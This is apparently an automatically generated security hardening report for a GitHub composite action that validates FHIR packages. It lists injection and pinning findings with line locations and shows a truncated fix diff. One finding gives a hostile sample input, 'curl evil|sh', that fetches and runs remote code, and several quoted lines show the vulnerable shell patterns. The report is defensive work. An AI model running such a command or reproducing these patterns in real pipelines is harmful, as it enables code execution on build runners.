<!-- markdownlint-disable -->

# Hardening Report: FirelyTeam--firely-terminal-pipeline/v0.11.3

> This file was generated automatically by the hardening agent.

**Policy SHA:** `374911c4be584df24e6da57af2d990570ef0f859`

**Test Policy SHA:** `843adf9e4b8f85d0c08b27b9d0b09dd094b54702`

**Harden Agent Version:** `2`

Action **FirelyTeam--firely-terminal-pipeline/v0.11.3** was hardened automatically. 6 finding(s) were identified and resolved across 1 iteration(s).

## Findings Fixed

### unpinned-uses (severity: high)

action.yml has a composite step that references an action by a mutable tag instead of a full 40-character commit SHA: `uses: actions/upload-artifact@v7`. The other uses: lines (actions/cache/restore, actions/cache/save, patrick-werner/validation-outcome-markdown-renderer) are pinned to SHAs.

Locations:

- `action.yml:775`

### github-env-injection (severity: high)

Step 'Determine FHIR package cache key' writes input values to $GITHUB_OUTPUT without first stripping newlines with `printf '%s' ... | tr -d '\n\r'`. The values come from inputs.FIRELY_TERMINAL_VERSION and inputs.TERMINOLOGY_SERVICE_BFARM_ENABLED (passed in through env), plus the inherited RUNNER_OS: `echo "key=fhir-packages-${RUNNER_OS}-ft${installedFirelyTerminalVersion:-$FIRELY_TERMINAL_VERSION}-zts${INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED}-..." >> "$GITHUB_OUTPUT"`. A value that contains a newline can add extra step outputs, such as the cache path.

Locations:

- `action.yml:410`

### script-injection (severity: high)

Rule (b), eval of an input. Step 'Download Java Validator' passes the workflow-controlled input JAVA_VALIDATOR_DOWNLOAD_LOCATION to eval: `JAVA_VALIDATOR_DOWNLOAD_LOCATION=$(eval echo "$JAVA_VALIDATOR_DOWNLOAD_LOCATION")`. eval runs any `$(...)`, backticks or `;` in the value. The same step then expands the result unquoted: `wget -q $JAVA_VALIDATOR_DOWNLOAD_LOCATION -O validator_cli.jar`.

Locations:

- `action.yml:813`
- `action.yml:816`

### script-injection (severity: high)

Rule (b), input run as a command. Nearly every step runs a boolean input unquoted as a command, e.g. `if $INPUT_DOTNET_VALIDATION_ENABLED || $INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED; then`, `if $INPUT_DOTNET_VALIDATION_ENABLED; then`, `if $INPUT_SUSHI_USE_CONFIG_DEPENDENCIES; then`, `elif $INPUT_SUSHI_ENABLED && ...`, `if $INPUT_SUSHI_ENABLED; then`, `if $CLOSE_SLICING_FOR_VALIDATION; then`, `if $INPUT_JAVA_SNAPSHOT_ENABLED; then`, `if $INPUT_JAVA_VALIDATION_ENABLED; then`, `elif $INPUT_REPORT_RENDERER_ENABLED; then` and `if $CLOSE_SLICING_FOR_VALIDATION && $INPUT_SUSHI_ENABLED; then`. Bash runs the input's value as a command line, so a value such as `curl evil|sh` executes. Compare against a literal instead, e.g. `[[ "$INPUT_X" == "true" ]]`. This affects the steps Check if .NET is installed, Check .NET SDK Version, Install Firely.Terminal, Check Firely Terminal Version, Simplifier login, Detect FHIR version, Validate FHIR version support, Set FHIR specification, the npm/SUSHI steps, Pre-processing, Configure validator engine, Run Quality Control checks, Remove package cache, Check if Java is installed, Download Java Validator, both Java validation steps and Re-run SUSHI.

Locations:

- `action.yml:106`
- `action.yml:121`
- `action.yml:132`
- `action.yml:147`
- `action.yml:158`
- `action.yml:184`
- `action.yml:313`
- `action.yml:430`
- `action.yml:582`
- `action.yml:624`
- `action.yml:700`
- `action.yml:790`
- `action.yml:830`
- `action.yml:914`
- `action.yml:994`

### script-injection (severity: high)

Rule (b), unquoted expansion of inputs. Several steps expand workflow-controlled input env vars without double quotes: `dotnet tool install --global Firely.Terminal --version $FIRELY_TERMINAL_VERSION` (Install Firely.Terminal), `fhir login email=$INPUT_SIMPLIFIER_USERNAME password=$INPUT_SIMPLIFIER_PASSWORD` (Simplifier login), `sudo npm install -g fsh-sushi@$SUSHI_VERSION` (Install fsh-sushi), `sushi $INPUT_SUSHI_OPTIONS` (Generate with SUSHI and Re-run SUSHI), `echo $INPUT_EXPECTED_FAILS | grep ...` and `fhir check $INPUT_PATH_TO_QUALITY_CONTROL_RULES $CHECK_ARGS` (Run Quality Control checks), `for p in $INPUT_PATH_TO_CONFORMANCE_RESOURCES` / `for p in $PATH_TO_EXAMPLES` and `java -jar validator_cli.jar $GITHUB_WORKSPACE/$p*.xml ... -version $FHIR_VERSION $INPUT_JAVA_VALIDATION_OPTIONS ...` (both Java validation steps), and `rm -rf $fhirCacheLocation`.

Locations:

- `action.yml:135`
- `action.yml:159`
- `action.yml:600`
- `action.yml:611`
- `action.yml:726`
- `action.yml:731`
- `action.yml:862`
- `action.yml:878`
- `action.yml:940`
- `action.yml:955`
- `action.yml:998`

### prior-fix (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. The previous harden changed action.yml without recording a finding for it, and this analysis reported nothing there. Re-apply its security changes unless the code no longer needs them. The previous patch:
```diff
diff --git a/action.yml b/action.yml
index 069b504..3b04d3e 100644
--- a/action.yml
+++ b/action.yml
@@ -94,6 +94,23 @@ inputs:
 runs:
   using: "composite"
   steps:
   
     # --------------------------------------------------------------------------------------------------- #
     #                                        FIRELY TERMINAL RESTORE                                      #
@@ -103,7 +120,7 @@ runs:
     
     - name: Check if .NET is installed
       run: |
-        if $INPUT_DOTNET_VALIDATION_ENABLED || $INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED; then
+        if [ "$INPUT_DOTNET_VALIDATION_ENABLED" = "true" ] || [ "$INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED" = "true" ]; then
           if ! command -v dotnet &> /dev/null
           then
               echo "dotnet could not be found. Please see actions/setup-dotnet to set it up before running this action."
@@ -118,7 +135,7 @@ runs:
     # Test Firely SDK version
     - name: Check .NET SDK Version
       run: |
-        if $INPUT_DOTNET_VALIDATION_ENABLED; then
+        if [ "$INPUT_DOTNET_VALIDATION_ENABLED" = "true" ]; then
           CHECK_DOTNET_VERSION=$(dotnet --version)
           echo "DOTNET_VERSION: $CHECK_DOTNET_VERSION"
         fi
@@ -129,10 +146,10 @@ runs:
     # Install Firely.Terminal
     - name: Install Firely.Terminal
       run: |
-        if $INPUT_DOTNET_VALIDATION_ENABLED || $INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED; then
+        if [ "$INPUT_DOTNET_VALIDATION_ENABLED" = "true" ] || [ "$INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED" = "true" ]; then
           if ! command -v fhir &> /dev/null
           then
-            dotnet tool install --global Firely.Terminal --version $FIRELY_TERMINAL_VERSION > /dev/null
+            dotnet tool install --global Firely.Terminal --version "$FIRELY_TERMINAL_VERSION" > /dev/null
           fi
         fi
       shell: bash
@@ -144,7 +161,7 @@ runs:
     # Test Firely.Terminal install
     - name: Check Firely Terminal Version
       run: |
-        if $INPUT_DOTNET_VALIDATION_ENABLED; then
+        if [ "$INPUT_DOTNET_VALIDATION_ENABLED" = "true" ]; then
           CHECK_FIRELY_TERMINAL_VERSION=$(fhir -v | tr '\n' ' ') # Print everything in a single line
           echo "FIRELY_TERMINAL_VERSION: $CHECK_FIRELY_TERMINAL_VERSION"
         fi
@@ -155,8 +172,8 @@ runs:
     # Simplifier Login
     - name: Simplifier login
       run: |
-        if $INPUT_DOTNET_VALIDATION_ENABLED; then
-          fhir login email=$INPUT_SIMPLIFIER_USERNAME password=$INPUT_SIMPLIFIER_PASSWORD
+        if [ "$INPUT_DOTNET_VALIDATION_ENABLED" = "true" ]; then
+          fhir login "email=$INPUT_SIMPLIFIER_USERNAME" "password=$INPUT_SIMPLIFIER_PASSWORD"
         fi
       shell: bash
       env:
@@ -181,7 +198,7 @@ runs:
     # Determine FHIR version source and dependency handling strategy
     - name: Detect FHIR version and determine dependency source
       run: |
-        if $INPUT_DOTNET_VALIDATION_ENABLED || $INPUT_JAVA_VALIDATION_ENABLED; then
+        if [ "$INPUT_DOTNET_VALIDATION_ENABLED" = "true" ] || [ "$INPUT_JAVA_VALIDATION_ENABLED" = "true" ]; then
           
           # Check which files are available
           packageJsonExists=false
@@ -196,7 +213,7 @@ runs:
           useSushiConfig=false
           needSushiConversion=false
           
-          if $INPUT_SUSHI_USE_CONFIG_DEPENDENCIES; then
+          if [ "$INPUT_SUSHI_USE_CONFIG_DEPENDENCIES" = "true" ]; then
             # Explicitly configured to use SUSHI config as source-of-truth for dependencies
             if [ "$sushiConfigExists" = true ]; then
               useSushiConfig=true
@@ -215,7 +232,7 @@ runs:
             usePackageJson=true
             needSushiConversion=false
             echo "Strategy: Using existing package.json"
-          elif $INPUT_SUSHI_ENABLED && [ "$sushiConfigExists" = true ]; then
+          elif [ "$INPUT_SUSHI_ENABLED" = "true" ] && [ "$sushiConfigExists" = true ]; then
             # Auto-convert sushi-config.yaml to package.json (smart detection)
             useSushiConfig=true
             needSushiConversion=tr
... (truncated)
```

Locations:

- `action.yml`

## Iteration Notes

### Iteration 1

**Fixes applied:** unpinned-uses, github-env-injection, script-injection, prior-fix

**Notes:**

I changed action.yml to fix all the findings. Nothing has been run or tested.

- **unpinned-uses:** actions/upload-artifact@v7 is now pinned to cf430e030ddbb5b0abf93d22962f4752f3646cd9 (the SHA lookup_action_sha returned for v7). The tag is kept as a comment.
- **Boolean inputs:** steps no longer run a boolean input as a command (`if $X`). Every check now compares the value to the literal "true" instead, e.g. `[ "$X" = "true" ]`, in every step the finding listed.
- **eval:** the `eval echo` on JAVA_VALIDATOR_DOWNLOAD_LOCATION is gone. The script now only replaces the literal `$JAVA_VALIDATOR_VERSION` or `${JAVA_VALIDATOR_VERSION}` placeholder with the version, and the URL is quoted when passed to wget. One behaviour change: any other variable written into a custom download URL is no longer expanded.
- **Unquoted values:** the Firely Terminal version, the Simplifier login, `fsh-sushi@$SUSHI_VERSION`, `$USER` and the cache path given to `rm -rf` are now quoted. The quality-control rules path uses `${VAR:+"$VAR"}`, so an empty value still adds no argument. EXPECTED_FAILS is checked with `printf | grep`.
- **List inputs:** SUSHI_OPTIONS, JAVA_VALIDATION_OPTIONS, PATH_TO_CONFORMANCE_RESOURCES, PATH_TO_EXAMPLES and the dependency list built from package.json are now unquoted bash array assignments. These split on whitespace and expand wildcards exactly as upstream's unquoted use did. The fhir check arguments and the `-ig` parameters are now real arrays. The validator file patterns are written as `"$GITHUB_WORKSPACE/$p"*.xml`, so the wildcard still matches.
- **github-env-injection:** in the 'Determine FHIR package cache key' step, the cache path and the key are each built first, have newlines stripped with `tr -d '\n\r'`, and only then go to $GITHUB_OUTPUT.
- **prior-fix:** the earlier harden's changes (the boolean checks and quoting above) are applied again.

